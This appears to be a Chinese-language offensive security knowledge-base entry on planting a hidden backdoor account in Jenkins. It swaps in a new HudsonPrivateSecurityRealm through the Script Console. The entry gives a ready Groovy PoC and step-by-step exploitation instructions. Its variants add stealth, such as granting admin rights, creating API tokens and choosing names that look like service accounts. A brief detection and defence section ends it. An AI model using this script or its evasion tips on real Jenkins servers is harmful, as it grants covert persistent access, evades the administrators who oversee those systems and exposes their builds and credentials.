---
id: web-java-component-jenkins-hudson-private-security-realm-hidden-account
title: Jenkins Script Console 用 HudsonPrivateSecurityRealm 创建隐藏账号：UI 用户列表不可见但可正常登录的持久化后门
type: scenario
domain: web
path: web/java/component
technique: jenkins-hudson-private-security-realm-hidden-account
tags:
- java
- jenkins
- groovy
- script-console
- persistence
- backdoor
- account
- security-realm
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:47:27+08:00'
  notes: 已对照原文核对：HudsonPrivateSecurityRealm(false)+createAccount+setSecurityRealm+save 脚本、UI 不可见但可登录的实测观察与原文一致；未在 Jenkins 环境复跑，UI 不可见行为随版本/插件可能有差异。
url: /docs/web/java/component/web-java-component-jenkins-hudson-private-security-realm-hidden-account/
draft: false
kb_aliases:
- Jenkins 隐藏账号
- HudsonPrivateSecurityRealm
- createAccount 后门
- Jenkins 持久化
- 安全域替换
---

## 一句话结论

在 Jenkins Script Console 中执行 Groovy：`def realm = new HudsonPrivateSecurityRealm(false); realm.createAccount("USERNAME","PASSWORD"); Jenkins.instance.setSecurityRealm(realm); Jenkins.instance.save()`，即可创建一个在用户管理界面看不到、但能用 `/login` 正常登录的账号；文章实测该账号可登录 Jenkins 控制台，形成持久化后门。

## 原理

- **HudsonPrivateSecurityRealm 是 Jenkins 内置本地用户库**：`createAccount(user, pass)` 在安全域内创建用户条目（通常写入 `JENKINS_HOME/users/<name>/config.xml`，密码以哈希保存），并把该用户加入 realm 的用户表。
- **替换安全域并持久化**：`Jenkins.instance.setSecurityRealm(realm)` 把当前安全域换成新构造的 `HudsonPrivateSecurityRealm(false)`，`instance.save()` 把全局配置写盘，重启后账号仍在。
- **为什么 UI 看不到**：账号是直接通过模型 API 写进 realm 的，而不是走“管理用户 → 新建用户”的页面流程；用户管理页可能按旧的用户列表/页面状态渲染，因此界面上不显示该用户，但登录认证走的是 realm 的用户存储，账号仍可认证成功（文章实测；不同版本/插件下表现可能不同）。
- **为什么成立**：Script Console 给的是 Jenkins JVM 内的任意 Groovy 与 Jenkins 模型访问权限，安全域只是普通对象；创建账号、替换安全域、保存配置都是管理 API 的合法调用，不需要额外漏洞。
- **与直接改 config.xml 的区别**：本手法通过运行时模型对象完成，立即生效且不需要重启；`save()` 负责落盘。

## 触发条件

- 已获得 Jenkins 管理员权限或 Script Console 执行权限（或其它控制器 Groovy 执行点）。
- 脚本审批/沙箱允许使用 `jenkins.model.*`、`hudson.security.*`（或沙箱关闭）。
- 目标使用或可切换到 `HudsonPrivateSecurityRealm`（外部 SSO/LDAP 域可能覆盖本地账号，需确认）。
- 账号创建后具备所需权限（默认新账号可能无管理员权限，需要额外授权或结合矩阵授权策略）。

## 利用步骤

1. 在 Script Console 确认当前安全域：`println Jenkins.instance.securityRealm`。
2. 执行创建脚本（替换 USERNAME/PASSWORD），调用 `createAccount` 并 `setSecurityRealm`、`save()`。
3. 退出当前会话，用新账号访问 `/login` 登录，验证可用。
4. 检查“管理用户”页面：账号可能不显示（文章观察），但登录与 API 调用可用。
5. 需要管理员能力时，通过矩阵授权/角色策略给该账号授权，或再创建 API Token 便于后续访问。
6. 清理：删除 `users/<name>` 并恢复原安全域配置。

## PoC

```groovy
import jenkins.model.*
import hudson.security.*
def instance = Jenkins.getInstance()
def hudsonRealm = new HudsonPrivateSecurityRealm(false)
hudsonRealm.createAccount("USERNAME","PASSWORD")
instance.setSecurityRealm(hudsonRealm)
instance.save()
```

## 变体与关联

- 变体：创建后追加 API Token、授予 Overall/Administer、使用看似服务账号的用户名降低被发现概率；也可在已有 `HudsonPrivateSecurityRealm` 上直接 `createAccount`。
- 关联：[[web-java-component-jenkins-script-console-master-key-credential-decrypt]]（Script Console 读 master.key/credentials.xml 解密凭据）；[[pentest-initial-access-jenkins-initial-admin-password-file-read]]（读 initialAdminPassword 进控制台）；[[web-java-component-jenkins-remotingdiagnostics-agent-groovy-spray]]（控制器到 agent 的批量执行）。
- 边界：Jenkins 使用外部 SSO/LDAP 安全域时，本地 `HudsonPrivateSecurityRealm` 账号可能不参与认证；沙箱/脚本审批拦截模型访问时失效；新账号默认无权限，需要额外授权。

## 检测与防御

- 检测：`JENKINS_HOME/users/` 出现未知用户目录或 config.xml 变更；全局配置中 `securityRealm` 被替换；Script Console 出现 `HudsonPrivateSecurityRealm`/`createAccount`/`setSecurityRealm`；未知账号登录日志。
- 防御：限制 Script Console 与管理员权限；启用脚本审批/Groovy 沙箱；使用外部 IdP/MFA 并禁用本地账号；监控 users 目录与全局配置变更；定期审计登录日志与账号列表。
